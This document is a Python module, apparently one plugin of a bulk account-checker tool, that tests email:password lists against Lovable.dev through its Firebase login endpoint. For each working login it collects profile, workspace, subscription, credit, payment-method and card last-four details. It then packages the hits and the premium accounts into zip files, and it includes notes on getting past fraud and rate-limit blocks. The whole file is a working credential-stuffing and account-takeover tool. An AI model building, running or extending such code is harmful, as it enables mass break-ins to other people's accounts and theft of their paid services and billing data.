"""Lovable.dev checker (requests-only, no browser).

Firebase Auth (project gpt-engineer-390607, public web apiKey
from lovable.dev bundle) proven dummy 2026-12-15:
  POST identitytoolkit.googleapis.com/v1/accounts:signInWithPassword
  dummy -> 400 INVALID_LOGIN_CREDENTIALS (real verdict, no
  captcha). Sample of Mohamad file: valid passwords may return
  mfaPendingCredential (MFA account, password proven, no token).
Capture with Firebase ID token on api.lovable.dev (endpoints
from public bundle): GET /profile/@me, GET /user/workspaces,
then per workspace GET /workspaces/{id}/credit-balance,
/workspaces/{id}/plans, /workspaces/{id}/payment-methods,
/v2/workspaces/{id}/projects. Premium = active paid plan
(Pro/Business/Enterprise/paid tier or active subscription).
On-hold/expired separate via classify.py. Hide missing.
Credentials direct/CHECKER_PROXY only. Tokens never printed.
"""
from __future__ import annotations

import streamcheck as sc

SERVICE = "Lovable"
EMOJI = "💜"
CMD = "lovable"
TV_CMD = "lovable"
BULK_CAP = 500
BULK_CONCURRENCY = 10  # Firebase auth, adaptive gate
STOP_VERDICTS = sc.STOP_VERDICTS
MAX_ACCOUNTS_PER_CODE = sc.MAX_ACCOUNTS_PER_CODE
FIREBASE_KEY = "AIzaSyBQNjlw9Vp4tP4VVeANzyPJnqbG2wLbYPw"
API = "https://api.lovable.dev"
SESSION_COOKIE_NAMES = ()

parse_lovable_accounts_detailed = sc.parse_accounts_detailed
decode_qr_image = sc.decode_qr_image
_account_strength = sc.account_strength


def parse_lovable_cookies(data, filename=""):
    return []


def extract_lovable_code(text):
    return None


def _fail(verdict, detail, email=None, alive=False, cap=None):
    capture = {"email_masked": sc.mask_email(email),
               "checked_at": sc.checked_at()}
    if cap:
        capture.update(cap)
    return {"alive": alive, "verdict": verdict,
            "detail": detail, "email": email,
            "capture": capture, "token": None}


_SENSITIVE = {"token", "accesstoken", "refreshtoken", "password",
              "idtoken", "email", "secret", "apikey", "api_key"}


def _flatten(obj, prefix="", out=None, depth=0):
    out = {} if out is None else out
    if depth > 6:
        return out
    if isinstance(obj, dict):
        for k, v in obj.items():
            if str(k).lower().replace("_", "") in _SENSITIVE:
                continue
            path = "%s.%s" % (prefix, k) if prefix else str(k)
            if isinstance(v, dict):
                if v:
                    _flatten(v, path, out, depth + 1)
            elif isinstance(v, list):
                if v and all(not isinstance(x, (dict, list))
                             for x in v):
                    out[path] = ", ".join(str(x)[:40]
                                          for x in v[:6])
                elif v:
                    out[path + " (count)"] = len(v)
                    for x in v[:3]:
                        _flatten(x, path, out, depth + 1)
            elif v not in (None, ""):
                out[path] = v if isinstance(
                    v, (bool, int, float)) else str(v)[:80]
    elif isinstance(obj, list):
        for x in obj[:3]:
            _flatten(x, prefix, out, depth + 1)
    return out


def _extra_fields(*bodies):
    extra = {}
    for body in bodies:
        if isinstance(body, dict):
            for path, value in _flatten(body).items():
                extra.setdefault(path, value)
    return dict(list(extra.items())[:60])


def _deep(obj, keys):
    return sc.deep(obj, keys)


_PAID_WORDS = ("pro", "business", "enterprise", "paid",
               "premium", "team", "scale", "growth")


def build_capture(email, login_data, profile, workspaces,
                  workspace_detail=None, live_check=""):
    login_data = login_data or {}
    profile = profile or {}
    workspaces = workspaces if isinstance(workspaces, list) else []
    detail = workspace_detail or {}
    ws = workspaces[0] if workspaces and isinstance(
        workspaces[0], dict) else {}
    merged = {"workspace": ws, "detail": detail,
              "profile": profile}
    plan_raw = _deep(merged, ("plan_name", "plan", "tier",
                              "subscription_plan", "plan_type",
                              "current_plan", "billing_plan"))
    if isinstance(plan_raw, dict):
        plan_raw = plan_raw.get("name") or plan_raw.get("id")
    status_text = str(_deep(merged, (
        "subscription_status", "status", "billing_status")) or "")
    expiry_raw = _deep(merged, (
        "current_period_end", "period_end", "expiry",
        "expires_at", "next_billing_date", "renewal_date",
        "billing_period_ends_at", "subscription_end"))
    expiry = sc.fmt_date(expiry_raw)
    days = sc.days_left(expiry)
    credits = _deep(merged, ("available_credits", "credits",
                             "credit_balance", "balance",
                             "remaining_credits"))
    if isinstance(credits, dict):
        credits = credits.get("available_credits") or \
            credits.get("amount") or credits.get("balance")
    projects = _deep(detail, ("projects_count", "project_count"))
    if projects is None and isinstance(
            detail.get("projects"), list):
        projects = len(detail["projects"])
    plan_text = str(plan_raw or "").lower()
    paid = any(w in plan_text for w in _PAID_WORDS) and \
        "free" not in plan_text
    on_hold = any(w in status_text.lower() for w in
                  ("hold", "pause", "grace", "past_due",
                   "payment_failed", "suspended", "unpaid")) \
        or None
    expired = bool(days is not None and days < 0 and paid)
    premium = bool(paid and not on_hold and not expired)
    alive = bool(login_data)
    if premium:
        plan = str(plan_raw)
        if "lovable" not in plan.lower():
            plan = "Lovable " + plan.title()
    elif expired:
        plan = "Lovable %s (expired)" % str(plan_raw).title()
    elif alive and (ws or profile):
        plan = "Free / no subscription"
    elif alive:
        plan = None
    else:
        plan = None
    cap = {
        "membership": ("Premium" if premium else
                       "On-Hold" if on_hold else
                       "Expired" if expired else
                       "Free" if plan else None),
        "plan": plan,
        "subscription_status": (
            "On Hold" if on_hold else
            "Expired" if expired else
            status_text or ("Active" if premium else
                            "No subscription" if plan
                            else None)),
        "is_premium": premium if alive else None,
        "plan_active": bool(premium) if alive else None,
        "expiry": expiry,
        "next_payment_date": expiry,
        "days_left": days,
        "auto_renew": _deep(merged, ("auto_renew",
                                     "cancel_at_period_end")),
        "on_hold": on_hold,
        "trial": _deep(merged, ("trial", "is_trial",
                                "trial_status")),
        "price": sc.scalar(_deep(merged, ("price", "amount",
                                          "plan_price"))),
        "currency": sc.scalar(_deep(merged, ("currency",))),
        "payment_method": sc.scalar(_deep(merged, (
            "payment_method", "card_brand", "brand"))),
        "payment_last4": sc.scalar(_deep(merged, (
            "last4", "card_last4", "last_four"))),
        "credits": sc.scalar(credits),
        "workspaces_count": len(workspaces) if alive else None,
        "workspace_name": sc.scalar(ws.get("name")),
        "workspace_id": sc.scalar(ws.get("id") or
                                  ws.get("workspace_id")),
        "projects_count": projects,
        "username": sc.scalar(profile.get("username") or
                              login_data.get("displayName")),
        "display_name": sc.scalar(
            profile.get("display_name") or
            profile.get("name") or
            login_data.get("displayName")),
        "email_masked": sc.mask_email(email),
        "email_verified": _deep(
            {"p": profile, "l": login_data},
            ("email_verified", "emailVerified", "verified")),
        "country": sc.scalar(_deep(merged, ("country",
                                            "country_code"))),
        "member_since": sc.fmt_date(_deep(
            {"p": profile, "w": ws},
            ("created_at", "createdAt", "member_since"))),
        "mfa": bool(login_data.get("mfaPendingCredential"))
            or None,
        "extra_fields": _extra_fields(
            {"profile": profile, "workspace": ws,
             "detail": detail}),
        "account_id": sc.scalar(login_data.get("localId")),
        "login_route": None,
        "live_check": live_check or None,
        "checked_at": sc.checked_at(),
    }
    if isinstance(cap["auto_renew"], bool):
        cap["auto_renew"] = "ON" if cap["auto_renew"] else "OFF"
    return cap


def _api_get(s, token, path):
    resp = sc.request(s, "get", API + path, timeout=20,
                      headers={"Authorization":
                               "Bearer " + token})
    if resp.status_code == 200:
        return sc.resp_json(resp)
    return None


def check_lovable_account(email, password, session=None):
    s = session or sc.make_session(
        "https://identitytoolkit.googleapis.com",
        "https://lovable.dev/login")
    try:
        resp = sc.request(
            s, "post",
            "https://identitytoolkit.googleapis.com/v1/"
            "accounts:signInWithPassword?key=" + FIREBASE_KEY,
            timeout=25,
            headers={"Origin": "https://lovable.dev",
                     "Referer": "https://lovable.dev/login",
                     "X-Client-Version":
                         "Chrome/JsCore/11.0.0/FirebaseCore-web"},
            json={"email": email, "password": password,
                  "returnSecureToken": True})
    except Exception as exc:
        verdict = ("network_timeout" if sc._is_timeout(exc)
                   else "network")
        return _fail(verdict,
                     "Lovable login %s — password NOT proven "
                     "wrong." % type(exc).__name__, email)
    body = sc.resp_json(resp)
    if resp.status_code != 200:
        msg = str((body.get("error") or {}).get("message") or "")
        if msg in ("INVALID_LOGIN_CREDENTIALS",
                   "EMAIL_NOT_FOUND", "INVALID_PASSWORD",
                   "INVALID_EMAIL"):
            return _fail("wrong_password",
                         "Lovable email/password doesn't "
                         "match.", email)
        if "BLOCKING_FUNCTION" in msg or \
                "suspicious activity" in msg.lower():
            return _fail("bot_blocked",
                         "Lovable denied login due to "
                         "suspicious activity (fraud check "
                         "on network/device) — password NOT "
                         "proven wrong, plan unknown. "
                         "Cooldown, then try from usual "
                         "network/browser.", email)
        if "TOO_MANY_ATTEMPTS" in msg or \
                "USER_DISABLED" in msg:
            return _fail("rate_limited" if "TOO_MANY" in msg
                         else "login_rejected",
                         "Lovable %s — password NOT proven "
                         "wrong." % msg, email)
        classified = sc.classify_error(
            SERVICE, resp.status_code, resp.text or "")
        if classified:
            return _fail(classified[0], classified[1], email)
        return _fail("login_rejected",
                     "Lovable login HTTP %s %s — not proven "
                     "wrong password." % (resp.status_code, msg),
                     email)
    if body.get("mfaPendingCredential"):
        cap = build_capture(email, body, {}, [],
                            live_check="password ok; MFA "
                                       "required, no token")
        cap["login_route"] = "Firebase mail:pass (MFA)"
        cap["is_premium"] = None
        cap["plan"] = None
        cap["membership"] = None
        return {"alive": True, "verdict": "mfa_required",
                "detail": "Lovable password ok — MFA "
                          "required, plan unknown.",
                "email": email, "capture": cap, "token": None}
    token = body.get("idToken") or ""
    notes = "login ok"
    profile = {}
    workspaces = []
    detail = {}
    try:
        p = _api_get(s, token, "/profile/@me")
        if isinstance(p, dict):
            profile = p.get("data") or p
            notes += "; profile ok"
        w = _api_get(s, token, "/user/workspaces")
        if isinstance(w, dict):
            workspaces = (w.get("workspaces") or
                          w.get("data") or [])
        elif isinstance(w, list):
            workspaces = w
        if workspaces:
            notes += "; workspaces %d" % len(workspaces)
            ws_id = (workspaces[0].get("id") or
                     workspaces[0].get("workspace_id"))
            if ws_id:
                for name, path in (
                        ("credit_balance",
                         "/workspaces/%s/credit-balance"
                         % ws_id),
                        ("plans",
                         "/workspaces/%s/plans" % ws_id),
                        ("payment_methods",
                         "/workspaces/%s/payment-methods"
                         % ws_id),
                        ("projects",
                         "/v2/workspaces/%s/projects"
                         % ws_id)):
                    try:
                        d = _api_get(s, token, path)
                        if d is not None:
                            detail[name] = d
                    except Exception:
                        pass
                if detail:
                    notes += "; capture %s" % ",".join(detail)
    except Exception as exc:
        notes += "; capture %s" % type(exc).__name__
    cap = build_capture(email, body, profile, workspaces,
                        detail, live_check=notes)
    cap["login_route"] = "Firebase mail:pass"
    return {"alive": True, "verdict": "alive",
            "detail": "Lovable login ok.", "email": email,
            "capture": cap, "token": None}


def check_lovable_cookies(cookies, source_name=""):
    return _fail("session_expired",
                 "Lovable cookie files not supported — "
                 "send mail:pass.")


def try_lovable_tv_login(code, accounts, session_factory=None):
    return {"ok": False, "verdict": "tv_not_proven",
            "detail": "Lovable has no TV login.",
            "tried": 0, "account": None}


CAPTURE_ROWS = [
    ("Membership", "membership"), ("Plan", "plan"),
    ("Status", "subscription_status"),
    ("Premium", "is_premium"), ("Plan active", "plan_active"),
    ("Expiry", "expiry"),
    ("Next payment date", "next_payment_date"),
    ("Days left", "days_left"), ("Auto-renew", "auto_renew"),
    ("On Hold", "on_hold"), ("Trial", "trial"),
    ("Price", "price"), ("Currency", "currency"),
    ("Payment", "payment_method"),
    ("Card last4", "payment_last4"),
    ("Credits", "credits"),
    ("Workspaces", "workspaces_count"),
    ("Workspace", "workspace_name"),
    ("Workspace ID", "workspace_id"),
    ("Projects", "projects_count"),
    ("Username", "username"),
    ("Display name", "display_name"),
    ("Email", "email_masked"),
    ("Email verified", "email_verified"),
    ("Country", "country"), ("Member since", "member_since"),
    ("MFA", "mfa"), ("Extra fields", "extra_fields"),
    ("Account ID", "account_id"),
    ("Login route", "login_route"),
    ("Live check", "live_check"), ("Checked at", "checked_at"),
]
_FREE_NA = {"expiry", "next_payment_date", "days_left",
            "auto_renew", "on_hold", "trial", "price",
            "currency", "payment_method", "payment_last4"}
_GROUPS = [
    ("Plan", "crown", "👑",
     ("membership", "plan", "subscription_status",
      "is_premium", "plan_active", "expiry",
      "next_payment_date", "days_left", "auto_renew",
      "on_hold", "trial", "price", "currency", "credits")),
    ("Payment", "card", "💳",
     ("payment_method", "payment_last4")),
    ("Account", "user", "👤",
     ("workspaces_count", "workspace_name", "workspace_id",
      "projects_count", "username", "display_name",
      "email_masked", "email_verified", "country",
      "member_since", "mfa", "extra_fields", "account_id")),
    ("Check", "key", "🔑",
     ("login_route", "live_check", "checked_at")),
]


def plain_capture(cap, mailpass=None):
    return sc.plain_capture(cap, CAPTURE_ROWS, _FREE_NA, mailpass)


def format_lovable_card(cap, footer=None):
    return sc.format_card(SERVICE, EMOJI, cap, CAPTURE_ROWS,
                          _GROUPS, _FREE_NA, footer)


def format_lovable_failure(verdict, detail):
    return sc.format_failure(SERVICE, EMOJI, verdict, detail, CMD)


def format_lovable_progress(done, total, hits=0, premium=0,
                            free=0, failed=0, stage="checking",
                            skipped=0, elapsed_s=None,
                            last_hits=None, bad=None, errors=None,
                            on_hold=0, expired=0):
    return sc.format_progress(SERVICE, EMOJI, done, total, hits,
                              premium, free, failed, stage,
                              skipped, elapsed_s=elapsed_s,
                              last_hits=last_hits, bad=bad,
                              errors=errors, on_hold=on_hold,
                              expired=expired)


def format_lovable_summary(results, total, meta=None, stopped=None):
    return sc.format_summary(SERVICE, EMOJI, CMD, results,
                             total, meta, stopped)


def render_results_file(results, source_name="", meta=None,
                        stopped=None, total=None):
    return sc.render_results(SERVICE, CAPTURE_ROWS, _FREE_NA,
                             results, source_name, meta,
                             stopped, total)


def build_hits_zip(results, source_name=""):
    return sc.build_zip(SERVICE, CAPTURE_ROWS, _FREE_NA,
                        results, source_name)


def build_premium_zip(results, source_name=""):
    return sc.build_premium_zip(SERVICE, CAPTURE_ROWS,
                                _FREE_NA, results, source_name)
